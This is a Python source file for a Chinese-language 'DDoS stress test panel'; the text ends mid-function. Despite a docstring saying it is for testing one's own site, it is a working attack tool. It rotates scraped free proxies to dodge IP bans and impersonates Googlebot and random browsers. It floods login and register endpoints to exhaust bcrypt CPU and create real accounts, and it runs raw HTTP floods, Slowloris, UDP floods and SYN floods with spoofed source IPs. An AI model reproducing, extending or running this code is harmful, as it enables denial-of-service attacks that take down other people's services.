#!/usr/bin/env python3
"""
DDoS 压力测试面板 v4.0 — 代理池轮换版
- 集成 proxy.scdn.io 免费代理池
- 每个 worker 独立代理，IP 封禁自动切换
- TCP 连接复用 + 短超时 + 退避机制
- 仅用于测试自己拥有的网站！
"""

import json
import os
import asyncio as _asyncio
import random
import resource
import socket
import ssl
import sys
import string
import threading
import time
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed
from http.client import HTTPSConnection, HTTPConnection, HTTPException
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

# ========== 系统资源配置 ==========
try:
    soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    target_limit = min(hard, 8192)
    resource.setrlimit(resource.RLIMIT_NOFILE, (target_limit, hard))
    FD_LIMIT = target_limit
except (ValueError, OSError):
    FD_LIMIT = 256

SAFE_CONCURRENCY = min(1000, max(10, (FD_LIMIT - 128) // 2))  # 上限1000（约512MB线程栈，macOS可承受）

HOST = "127.0.0.1"
PORT = int(os.environ.get("DDPANEL_PORT", "8765"))
STATIC_DIR = Path(__file__).with_name("static")
PROXY_API = "https://proxy.scdn.io/api/get_proxy.php"

# ========== 攻击方法 ==========
ATTACK_METHODS = {
    "GET":      {"name": "GET Flood",   "desc": "标准 GET 洪水 + 随机参数", "icon": "🌊"},
    "POST":     {"name": "POST Flood",  "desc": "POST 洪水 + 随机表单数据", "icon": "📤"},
    "LOGIN":    {"name": "登录接口轰炸", "desc": "POST /auth/login JSON 爆破，打 bcrypt CPU", "icon": "🔑"},
    "REGISTER": {"name": "注册接口轰炸", "desc": "POST /api/auth/register 真实建号，bcrypt+DB写入", "icon": "📝"},
    "RANDOM":   {"name": "随机 UA 绕过","desc": "随机切换 UA/Referer/Accept 模拟多客户端", "icon": "🎭"},
    "BOT":      {"name": "Bot 绕过",    "desc": "模拟 Googlebot/Bingbot 搜索引擎爬虫", "icon": "🤖"},
    "STRESS":   {"name": "混合压力",    "desc": "GET+POST+随机IP头 混合攻击", "icon": "💣"},
    "COOKIE":   {"name": "Cookie 轰炸", "desc": "大量随机 Cookie + 代理轮换", "icon": "🍪"},
    "NULL":     {"name": "异常 Headers","desc": "空 UA + 异常请求头测试", "icon": "👻"},
}

# ========== User-Agent 库 ==========
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Googlebot/2.1 (+http://www.googlebot.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
    "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
    "DuckDuckBot/1.0; (+http://duckduckgo.com/duckduckbot.html)",
    "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)",
    "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
    "Twitterbot/1.0",
]

REFERERS = [
    "https://www.google.com/search?q=",
    "https://www.bing.com/search?q=",
    "https://www.baidu.com/s?wd=",
    "https://search.yahoo.com/search?p=",
    "https://duckduckgo.com/?q=",
    "https://www.google.com/",
    "https://www.facebook.com/",
    "https://twitter.com/",
]

# SSL context（跳过证书验证）
SSL_CONTEXT = ssl.create_default_context()
SSL_CONTEXT.check_hostname = False
SSL_CONTEXT.verify_mode = ssl.CERT_NONE


# ========== 代理池管理器（多源聚合）==========
PROXY_SOURCES = [
    # (名称, 类型, URL, 提取方式)
    ("scdn.io",      "json",  f"{PROXY_API}?protocol=http&count=30",   "scdn"),
    ("openproxy-http","text", "https://api.openproxylist.xyz/http.txt",  "line"),
    ("openproxy-s5", "text",  "https://api.openproxylist.xyz/socks5.txt","line"),
    ("geonode",      "json",  "https://proxylist.geonode.com/api/proxy-list?limit=50&page=1&sort_by=lastChecked&sort_type=desc&protocols=http,https", "geonode"),
    ("zdaye.com",    "html",  "https://www.zdaye.com/free/3/",          "table"),
    ("rinuo.com",    "html",  "https://www.rinuo.com/free/proxy",       "table"),
]

# 站大爷付费 API 提取链接（用户从 zdaye.com 后台复制粘贴，用 /api/proxy/set-source 设置）
CUSTOM_PROXY_URL = ""  # 例: https://www.zdaye.com/ShortProxy/api?api=XXX&num=100


def _parse_ip_port(raw):
    """从 ip:port 字符串解析，过滤内网和无效地址"""
    raw = raw.strip()
    if not raw or raw.startswith("#") or raw.startswith("0.0.0.0"):
        return None
    parts = raw.split(":")
    if len(parts) != 2:
        return None
    host, port_str = parts
    try:
        port = int(port_str)
    except ValueError:
        return None
    # 过滤内网
    if host.startswith(("127.", "10.", "192.168.", "172.16.", "172.17.",
                         "172.18.", "172.19.", "172.20.", "172.21.", "172.22.",
                         "172.23.", "172.24.", "172.25.", "172.26.", "172.27.",
                         "172.28.", "172.29.", "172.30.", "172.31.", "0.")):
        return None
    # IP 格式验证
    octets = host.split(".")
    if len(octets) != 4:
        return None
    for o in octets:
        try:
            v = int(o)
            if v < 0 or v > 255:
                return None
        except ValueError:
            return None
    return (host, port)


class ProxyManager:
    """线程安全的代理池，自动从多个免费源聚合"""

    def __init__(self):
        self._lock = threading.Lock()
        self._proxies = []          # [(host, port), ...]
        self._index = 0
        self._last_fetch = 0
        self._fetch_interval = 90  # 每90秒刷新
        self._bad_proxies = set()
        self._source_stats = {}     # 各源贡献统计

    def _fetch_url(self, url, timeout=10):
        """通用 HTTP 抓取"""
        try:
            req = urllib.request.Request(url, headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
            })
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return resp.read().decode("utf-8", errors="ignore")
        except Exception:
            return ""

    def _fetch_source(self, name, stype, url, parser):
        """从单个源抓取代理"""
        proxies = []
        try:
            body = self._fetch_url(url)
            if not body:
                return proxies

            if parser == "scdn":
                data = json.loads(body)
                if data.get("code") == 200 and data.get("data", {}).get("proxies"):
                    for p in data["data"]["proxies"]:
                        parsed = _parse_ip_port(p)
                        if parsed:
                            proxies.append(parsed)

            elif parser == "line":
                for line in body.splitlines():
                    parsed = _parse_ip_port(line)
                    if parsed:
                        proxies.append(parsed)

            elif parser == "geonode":
                data = json.loads(body)
                for p in data.get("data", []):
                    parsed = _parse_ip_port(f"{p['ip']}:{p['port']}")
                    if parsed:
                        proxies.append(parsed)

            elif parser == "table":
                # HTML 页面中提取 IP:PORT
                import re
                matches = re.findall(r'\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{2,5})\b', body)
                for m in matches:
                    parsed = _parse_ip_port(m)
                    if parsed:
                        proxies.append(parsed)

            if proxies:
                print(f"  [{name}] ✓ {len(proxies)} proxies")
            else:
                print(f"  [{name}] ✗ 0 proxies")
        except Exception as e:
            print(f"  [{name}] 异常: {e}")
        return proxies

    def refresh(self):
        """从所有源刷新代理池"""
        with self._lock:
            now = time.time()
            if now - self._last_fetch < 15:
                return
            self._last_fetch = now

        print(f"[代理池] 开始从 {len(PROXY_SOURCES)} 个源抓取...")
        all_proxies = []
        for name, stype, url, parser in PROXY_SOURCES:
            source_proxies = self._fetch_source(name, stype, url, parser)
            if source_proxies:
                self._source_stats[name] = len(source_proxies)
            all_proxies.extend(source_proxies)

        with self._lock:
            old_good = [p for p in self._proxies if p not in self._bad_proxies]
            seen = set(old_good)
            for p in all_proxies:
                if p not in seen:
                    seen.add(p)
                    old_good.append(p)
            self._proxies = old_good
            self._bad_proxies.clear()
            self._index = 0
            total = len(self._proxies)
            print(f"[代理池] 刷新完成: {total} 个可用代理 (新收 {len(all_proxies)}/{total} 总计)")

    def get_proxy(self):
        """轮询获取一个代理（不自动 refresh）"""
        with self._lock:
            if not self._proxies:
                return None
            if self._index >= len(self._proxies):
                self._index = 0
            proxy = self._proxies[self._index]
            self._index += 1
            return proxy

    def mark_bad(self, proxy):
        """标记代理失效（不再自动 refresh，由攻击循环负责补充）"""
        with self._lock:
            self._bad_proxies.add(proxy)
            if proxy in self._proxies:
                self._proxies.remove(proxy)

    def verify_proxies(self, target_host=None, target_port=443, max_keep=400):
        """asyncio 并发验证代理（CONNECT 隧道测试），只保留能转发到目标的"""
        proxies = list(self._proxies)[:2000]  # 最多测2000个
        if not proxies:
            return 0

        async def _test_one(proxy, sem):
            async with sem:
                host, port = proxy
                try:
                    reader, writer = await _asyncio.wait_for(
                        _asyncio.open_connection(host, port), timeout=2.0)
                    # 发送 CONNECT 隧道请求
                    connect_req = (f"CONNECT {target_host}:{target_port} HTTP/1.1\r\n"
                                   f"Host: {target_host}:{target_port}\r\n\r\n").encode()
                    writer.write(connect_req)
                    await _asyncio.wait_for(writer.drain(), timeout=2.0)
                    resp = await _asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), timeout=3.0)
                    writer.close()
                    try:
                        await writer.wait_closed()
                    except Exception:
                        pass
                    ok = b" 200" in resp.split(b"\r\n")[0]
                    return proxy, ok
                except Exception:
                    return proxy, False

        async def _run_all():
            sem = _asyncio.Semaphore(500)  # 事件循环内创建
            tasks = [_test_one(p, sem) for p in proxies]
            results = await _asyncio.gather(*tasks)
            alive = [p for p, ok in results if ok][:max_keep]
            with self._lock:
                self._proxies = alive
                self._bad_proxies.clear()
                self._index = 0
            print(f"[代理池] CONNECT 健康检查: {len(proxies)} 个中 {len(alive)} 个可转发到目标", flush=True)
            return len(alive)

        try:
            return _asyncio.run(_run_all())
        except Exception as e:
            print(f"[代理池] 健康检查异常: {e}", flush=True)
            return 0

    def should_refresh(self):
        return time.time() - self._last_fetch > self._fetch_interval

    @property
    def count(self):
        with self._lock:
            return len(self._proxies)


PROXY_MGR = ProxyManager()

# ========== L4 攻击模块 (SYN/UDP Flood) ==========
import struct as _struct
import subprocess as _subprocess

class L4State:
    """L4 洪水攻击状态"""
    def __init__(self):
        self.lock = threading.RLock()
        self.cancel = threading.Event()
        self.reset()

    def reset(self):
        with self.lock:
            self.status = "idle"       # idle | running | stopped | completed | failed
            self.target = None
            self.mode = None           # syn | udp
            self.port = 0
            self.threads = 0
            self.spoof = False
            self.started_at = None
            self.finished_at = None
            self.pkts_sent = 0
            self.errors = 0
            self.error = None
            self.worker = None

    def snapshot(self):
        with self.lock:
            elapsed = (time.monotonic() - self.started_at) if self.started_at and self.status == "running" else 0
            return {
                "status": self.status, "target": self.target, "mode": self.mode,
                "port": self.port, "threads": self.threads, "spoof": self.spoof,
                "startedAt": self.started_at, "finishedAt": self.finished_at,
                "pktsSent": self.pkts_sent, "errors": self.errors,
                "elapsed": round(elapsed, 1),
                "throughput": int(self.pkts_sent / elapsed) if elapsed > 0 else 0,
                "error": self.error,
            }

L4_STATE = L4State()

# ========== Raw HTTP Flood (DDoS-Ripper 风格) ==========
class RawFloodState:
    def __init__(self):
        self.lock = threading.RLock()
        self.cancel = threading.Event()
        self.reset()
    def reset(self):
        with self.lock:
            self.status = "idle"
            self.target = None
            self.port = 80
            self.threads = 0
            self.sent = 0
            self.errors = 0
            self.started_at = None
            self.finished_at = None
            self.error = None
    def snapshot(self):
        with self.lock:
            e = (time.monotonic() - self.started_at) if self.started_at and self.status == "running" else 0
            return {"status": self.status, "target": self.target, "port": self.port,
                    "threads": self.threads, "sent": self.sent, "errors": self.errors,
                    "startedAt": self.started_at, "finishedAt": self.finished_at,
                    "elapsed": round(e,1), "throughput": int(self.sent/e) if e>0 else 0,
                    "error": self.error}

RAW_STATE = RawFloodState()

def _raw_worker(target_ip, target_port, path, ua_pool):
    """Raw socket HTTP GET — 批量发包，GIL让渡，借鉴DDoS-Ripper"""
    import resource as _r
    try: _r.setrlimit(_r.RLIMIT_NOFILE, (8192, 8192))
    except: pass
    
    host_header = target_ip if target_port == 80 else f"{target_ip}:{target_port}"
    req_base = f"GET {{path}} HTTP/1.1\r\nHost: {host_header}\r\nUser-Agent: {{ua}}\r\nAccept: */*\r\nConnection: close\r\n\r\n"
    
    sent = 0; errs = 0; last_sync = time.monotonic()
    
    while not RAW_STATE.cancel.is_set():
        try:
            rand_path = path
            if "?" in path:
                rand_path = f"{path}&_={random.randint(0,999999999)}"
            else:
                rand_path = f"{path}?_={random.randint(0,999999999)}"
            
            req = req_base.format(path=rand_path, ua=random.choice(ua_pool))
            
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((target_ip, target_port))
            s.send(req.encode())
            s.close()
            sent += 1
            
            # 每50个包同步一次统计 + 让GIL
            if sent % 50 == 0:
                with RAW_STATE.lock:
                    RAW_STATE.sent += sent
                    RAW_STATE.errors += errs
                sent = 0; errs = 0
                time.sleep(0)
        except:
            errs += 1
            if errs > 100:  # 连续错误太多，歇一下
                time.sleep(0.01)
                errs = 0
    
    if sent or errs:
        with RAW_STATE.lock:
            RAW_STATE.sent += sent
            RAW_STATE.errors += errs

def run_raw_flood(config):
    import urllib.parse as _up, os as _os
    target = config["target"]
    port = config["port"]
    threads = config["threads"]
    duration = config["duration"]
    
    # 解析 URL 得到路径
    path = "/"
    if target.startswith("http"):
        parsed = _up.urlsplit(target)
        path = (parsed.path or "/") + ("?" + parsed.query if parsed.query else "")
        target = parsed.hostname
    elif "/" in target:
        parts = target.split("/", 1)
        target = parts[0]
        path = "/" + parts[1]
    
    try: target = socket.gethostbyname(target)
    except: pass
    
    # User-Agent 池
    ua_pool = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (X11; Linux i686; rv:109.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    ]
    
    RAW_STATE.target = f"{target}:{port}{path}"
    RAW_STATE.port = port
    RAW_STATE.threads = threads
    
    workers = []
    for _ in range(threads):
        t = threading.Thread(target=_raw_worker, args=(target, port, path, ua_pool), daemon=True)
        t.start()
        workers.append(t)
    
    deadline = time.monotonic() + duration
    while time.monotonic() < deadline and not RAW_STATE.cancel.is_set():
        time.sleep(1)
    
    RAW_STATE.cancel.set()
    for t in workers: t.join(timeout=2)
    
    with RAW_STATE.lock:
        RAW_STATE.status = "stopped" if RAW_STATE.cancel.is_set() else "completed"
        RAW_STATE.finished_at = time.time()

def validate_raw_config(payload):
    target = str(payload.get("target", "")).strip()
    if not target: raise ValueError("目标不能为空")
    port = int(payload.get("port", 80))
    if not 1 <= port <= 65535: raise ValueError("端口 1-65535")
    threads = int(payload.get("threads", 500))
    if not 1 <= threads <= 5000: raise ValueError("线程 1-5000")
    duration = int(payload.get("duration", 120))
    if not 1 <= duration <= 86400: raise ValueError("时长 1-86400s")
    return {"target": target, "port": port, "threads": threads, "duration": duration}


# ========== Slowloris 状态 ==========
class SlowlorisState:
    def __init__(self):
        self.lock = threading.RLock()
        self.reset()
    def reset(self):
        with self.lock:
            self.status = "idle"
            self.target = None
            self.port = 80
            self.connections = 0
            self.active = 0
            self.total = 0
            self.started_at = None
            self.finished_at = None
            self.error = None
            self._proc = None
    def snapshot(self):
        with self.lock:
            e = (time.monotonic() - self.started_at) if self.started_at and self.status == "running" else 0
            return {"status": self.status, "target": self.target, "port": self.port,
                    "connections": self.connections, "active": self.active, "total": self.total,
                    "startedAt": self.started_at, "finishedAt": self.finished_at,
                    "elapsed": round(e,1), "error": self.error}

SLOWLORIS_STATE = SlowlorisState()

def run_slowloris(config):
    import subprocess as _sp
    target, port, conns, duration = config["target"], config["port"], config["connections"], config["duration"]
    SLOWLORIS_STATE.target = target
    SLOWLORIS_STATE.port = port
    SLOWLORIS_STATE.connections = conns
    
    script = Path(__file__).with_name("slowloris.py")
    cmd = [sys.executable, "-u", str(script), target, str(port), str(conns), str(duration)]
    
    try:
        proc = _sp.Popen(cmd, stdout=_sp.PIPE, stderr=_sp.STDOUT, text=True, bufsize=1)
        SLOWLORIS_STATE._proc = proc
        while proc.poll() is None:
            line = proc.stdout.readline()
            if line:
                # 解析: "SLOW: active=N total=M"
                if line.startswith("SLOW:"):
                    for part in line.strip().split():
                        if part.startswith("active="):
                            SLOWLORIS_STATE.active = int(part.split("=")[1])
                        elif part.startswith("total="):
                            SLOWLORIS_STATE.total = int(part.split("=")[1])
            else:
                break
        proc.wait()
        with SLOWLORIS_STATE.lock:
            SLOWLORIS_STATE.status = "completed"
            SLOWLORIS_STATE.finished_at = time.time()
    except Exception as e:
        with SLOWLORIS_STATE.lock:
            SLOWLORIS_STATE.status = "failed"
            SLOWLORIS_STATE.error = str(e)
            SLOWLORIS_STATE.finished_at = time.time()

def validate_slowloris_config(payload):
    target = str(payload.get("target", "")).strip()
    if target.startswith("http://") or target.startswith("https://"):
        import urllib.parse as _up
        target = _up.urlsplit(target).hostname or target
    if not target:
        raise ValueError("目标不能为空")
    try: socket.gethostbyname(target)
    except: raise ValueError(f"无效目标: {target}")
    port = int(payload.get("port", 80))
    if not 1 <= port <= 65535: raise ValueError("端口 1-65535")
    conns = int(payload.get("connections", 500))
    if not 1 <= conns <= 5000: raise ValueError("连接数 1-5000")
    duration = int(payload.get("duration", 120))
    if not 1 <= duration <= 86400: raise ValueError("时长 1-86400s")
    return {"target": target, "port": port, "connections": conns, "duration": duration}


def _l4_checksum(data: bytes) -> int:
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + (data[i+1] if i+1 < len(data) else 0)
        s += w
    s = (s >> 16) + (s & 0xffff)
    s = ~s & 0xffff
    return s

def _l4_build_syn(src_ip: str, dst_ip: str, src_port: int, dst_port: int) -> bytes:
    ip_src = socket.inet_aton(src_ip)
    ip_dst = socket.inet_aton(dst_ip)
    ip_hdr = _struct.pack('!BBHHHBBH4s4s',
        0x45, 0, 40, random.randint(0,65535), 0, random.randint(64,255),
        socket.IPPROTO_TCP, 0, ip_src, ip_dst)
    ip_cs = _l4_checksum(ip_hdr)
    ip_hdr = _struct.pack('!BBHHHBBH4s4s',
        0x45, 0, 40, random.randint(0,65535), 0, random.randint(64,255),
        socket.IPPROTO_TCP, ip_cs, ip_src, ip_dst)
    tcp_hdr = _struct.pack('!HHIIBBHHH',
        src_port, dst_port, random.randint(0,4294967295), 0, 0x50, 0x02,
        random.randint(1024,65535), 0, 0)
    pseudo = _struct.pack('!4s4sBBH', ip_src, ip_dst, 0, socket.IPPROTO_TCP, 20)
    tcp_cs = _l4_checksum(pseudo + tcp_hdr)
    tcp_hdr = _struct.pack('!HHIIBBHHH',
        src_port, dst_port, random.randint(0,4294967295), 0, 0x50, 0x02,
        random.randint(1024,65535), tcp_cs, 0)
    return ip_hdr + tcp_hdr

def _l4_syn_worker(dst_ip, dst_port, spoof, local_ip):
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    batch = 0
    while not L4_STATE.cancel.is_set():
        try:
            src = f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}" if spoof else local_ip
            pkt = _l4_build_syn(src, dst_ip, random.randint(1024,65535), dst_port)
            sock.sendto(pkt, (dst_ip, 0))
            batch += 1
            if batch >= 100:
                with L4_STATE.lock: L4_STATE.pkts_sent += batch
                batch = 0
                time.sleep(0.001)
        except Exception:
            with L4_STATE.lock: L4_STATE.errors += 1
    if batch:
        with L4_STATE.lock: L4_STATE.pkts_sent += batch
    sock.close()

def _l4_udp_worker(dst_ip, dst_port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = random.randbytes(random.randint(256, 1400))
    addr = (dst_ip, dst_port)
    batch = 0
    while not L4_STATE.cancel.is_set():
        try:
            sock.sendto(payload, addr)
            batch += 1
            if batch >= 200:
                with L4_STATE.lock: L4_STATE.pkts_sent += batch
                batch = 0
                payload = random.randbytes(random.randint(256, 1400))
                time.sleep(0.001)
        except Exception:
            with L4_STATE.lock: L4_STATE.errors += 1
    if batch:
        with L4_STATE.lock: L4_STATE.pkts_sent += batch
    sock.close()

def run_l4_attack(config):
    """通过独立子进程运行 L4 攻击，避免 GIL 阻塞 HTTP 服务"""
    import os as _os, subprocess as _sp
    target = config["target"]
    port = config["port"]
    mode = config["mode"]
    threads = config["threads"]
    duration = config["duration"]
    spoof = config.get("spoof", False)

    L4_STATE.target = target
    L4_STATE.mode = mode
    L4_STATE.port = port
    L4_STATE.threads = threads
    L4_STATE.spoof = spoof

    if mode == "syn" and _os.geteuid() != 0:
        with L4_STATE.lock:
            L4_STATE.status = "failed"
            L4_STATE.error = "SYN Flood 需要 root 权限，请用 sudo 启动面板"
            L4_STATE.finished_at = time.time()
        return

    # 用 l4flood.py 子进程执行
    script = Path(__file__).with_name("l4flood.py")
    cmd = [sys.executable, "-u", str(script), mode, target, str(port), str(threads), str(duration)]
    if spoof:
        cmd.append("--spoof")
    if config.get("pps", 0) > 0:
        cmd.append(f"--pps={config['pps']}")

    try:
        proc = _sp.Popen(cmd, stdout=_sp.PIPE, stderr=_sp.STDOUT, text=True, bufsize=1)
        L4_STATE._proc = proc

        deadline = time.monotonic() + duration
        while time.monotonic() < deadline and not L4_STATE.cancel.is_set():
            # 读取子进程输出更新统计
            try:
                line = proc.stdout.readline()
                if line:
                    # 解析 stats 行: 格式 "STATS: sent=N errors=M"
                    if line.startswith("STATS:"):
                        for part in line.strip().split():
                            if part.startswith("sent="):
                                with L4_STATE.lock:
                                    L4_STATE.pkts_sent = int(part.split("=")[1])
                            elif part.startswith("errors="):
                                with L4_STATE.lock:
                                    L4_STATE.errors = int(part.split("=")[1])
                else:
                    break
            except Exception:
                pass

        L4_STATE.cancel.set()
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except _sp.TimeoutExpired:
            proc.kill()
            proc.wait()

    except Exception as e:
        with L4_STATE.lock:
            L4_STATE.status = "failed"
            L4_STATE.error = str(e)
            L4_STATE.finished_at = time.time()
        return

    with L4_STATE.lock:
        L4_STATE.status = "stopped" if L4_STATE.cancel.is_set() else "completed"
        L4_STATE.finished_at = time.time()

def validate_l4_config(payload):
    target = str(payload.get("target", "")).strip()
    if not target:
        raise ValueError("目标 IP 不能为空")
    # 自动从 URL 提取 IP/域名
    if target.startswith("http://") or target.startswith("https://"):
        import urllib.parse as _up
        target = _up.urlsplit(target).hostname or target
    # 基本 IP/域名格式检查
    try:
        socket.inet_aton(target)
    except Exception:
        try:
            socket.gethostbyname(target)
        except Exception:
            raise ValueError(f"无效的目标: {target}")
    mode = str(payload.get("mode", "udp")).strip().lower()
    if mode not in ("syn", "udp"):
        raise ValueError(f"不支持的模式: {mode}，请用 syn 或 udp")
    port = int(payload.get("port", 443))
    if not 1 <= port <= 65535:
        raise ValueError("端口范围 1-65535")
    threads = int(payload.get("threads", 100))
    if not 1 <= threads <= 2000:
        raise ValueError("线程数 1-2000")
    duration = int(payload.get("duration", 60))
    if not 1 <= duration <= 86400:
        raise ValueError("时长 1-86400 秒")
    spoof = bool(payload.get("spoof", False))
    if spoof and mode != "syn":
        raise ValueError("IP 伪造仅支持 SYN 模式")
    pps = int(payload.get("pps", 0) or 0)
    if pps < 0:
        raise ValueError("PPS 不能为负数")
    # 自动保护
    if pps == 0 and threads > 100:
        pps = 50000
    return {"target": target, "port": port, "mode": mode, "threads": threads, "duration": duration, "spoof": spoof, "pps": pps}

# ========== 状态管理 ==========
class RunState:
    def __init__(self):
        self.lock = threading.Lock()
        self.cancel = threading.Event()
        self.reset()

    def reset(self):
        self.status = "idle"
        self.target = None
        self.method = None
        self.use_proxy = False
        self.proxy_count = 0
        self.started_at = None
        self.finished_at = None
        self.completed = 0
        self.succeeded = 0
        self.failed = 0
        self.bytes_recv = 0
        self.conn_errors = 0
        self.proxy_switches = 0  # 代理切换次数
        self.latencies = []
        self.status_codes = {}
        self.error = None
        self.config = None

    def snapshot(self):
        with self.lock:
            lats = sorted(self.latencies)
            elapsed = 0
            if self.started_at:
                endpoint = self.finished_at or time.time()
                elapsed = max(0, endpoint - self.started_at)
            return {
                "status": self.status,
                "target": self.target,
                "method": self.method,
                "useProxy": self.use_proxy,
                "proxyCount": self.proxy_count,
                "proxySwitches": self.proxy_switches,
                "startedAt": self.started_at,
                "finishedAt": self.finished_at,
                "completed": self.completed,
                "succeeded": self.succeeded,
                "failed": self.failed,
                "connErrors": self.conn_errors,
                "bytesReceived": self.bytes_recv,
                "elapsed": round(elapsed, 3),
                "throughput": round(self.completed / elapsed, 2) if elapsed else 0,
                "bandwidth": round(self.bytes_recv / elapsed / 1024, 2) if elapsed else 0,
                "latency": {
                    "avg": round(sum(lats) / len(lats), 2) if lats else 0,
                    "p50": _pct(lats, 50),
                    "p95": _pct(lats, 95),
                    "p99": _pct(lats, 99),
                    "min": round(min(lats), 2) if lats else 0,
                    "max": round(max(lats), 2) if lats else 0,
                },
                "statusCodes": dict(sorted(self.status_codes.items(), key=lambda x: -x[1])[:20]),
                "error": self.error,
                "config": self.config,
                "limits": {
                    "maxConcurrency": SAFE_CONCURRENCY,
                    "fdLimit": FD_LIMIT,
                },
            }


STATE = RunState()


def _pct(values, pct):
    if not values: return 0
    idx = min(len(values) - 1, int((pct / 100) * len(values)))
    return round(values[idx], 2)


def _rand_str(n=12):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=n))


def _rand_params():
    return "&".join(f"{_rand_str(6)}={_rand_str(10)}" for _ in range(random.randint(1, 3)))


def _rand_cookies():
    return "; ".join(f"{_rand_str(6)}={_rand_str(20)}" for _ in range(random.randint(3, 8)))


# ========== HTTP 请求头 ==========
def build_headers(method, host):
    h = {"Host": host, "Accept": "*/*", "Connection": "keep-alive"}

    if method == "RANDOM":
        h["User-Agent"] = random.choice(UA_POOL)
        h["Accept"] = random.choice(["text/html", "application/json", "*/*", "text/plain,text/html"])
        h["Accept-Language"] = random.choice(["en-US,en;q=0.9", "zh-CN,zh;q=0.9", "ja-JP,ja;q=0.9",
                                               "ko-KR,ko;q=0.9", "de-DE,de;q=0.9"])
        h["Accept-Encoding"] = random.choice(["gzip, deflate, br", "gzip, deflate", "identity"])
        h["Cache-Control"] = random.choice(["no-cache", "max-age=0", "no-store"])
        h["Referer"] = random.choice(REFERERS) + _rand_str(8)

    elif method == "BOT":
        h["User-Agent"] = random.choice(UA_POOL[8:])
        h["Accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
        h["Accept-Language"] = "en-US,en;q=0.5"
        h["Accept-Encoding"] = "gzip, deflate"
        h["From"] = f"googlebot@{_rand_str(6)}.com"

    elif method == "STRESS":
        h["User-Agent"] = random.choice(UA_POOL[:8])
        h["X-Forwarded-For"] = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
        h["X-Real-IP"] = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
        h["Referer"] = random.choice(REFERERS) + _rand_str(8)

    elif method == "COOKIE":
        h["User-Agent"] = random.choice(UA_POOL[:8])
        h["Cookie"] = _rand_cookies()
        h["Referer"] = random.choice(REFERERS) + _rand_str(8)

    elif method == "LOGIN":
        h["User-Agent"] = random.choice(UA_POOL[:8])
        h["Accept"] = "application/json"
        h["Content-Type"] = "application/json"
        h["Accept-Language"] = random.choice(["en-US,en;q=0.9", "zh-CN,zh;q=0.9"])
        h["Origin"] = "https://" + host
        h["Referer"] = f"https://{host}/"
        h["X-Requested-With"] = "XMLHttpRequest"

    elif method == "REGISTER":
        h["User-Agent"] = random.choice(UA_POOL[:8])
        h["Accept"] = "application/json"
        h["Content-Type"] = "application/json"
        h["Accept-Language"] = random.choice(["en-US,en;q=0.9", "zh-CN,zh;q=0.9"])
        h["Origin"] = "https://" + host
        h["Referer"] = f"https://{host}/"
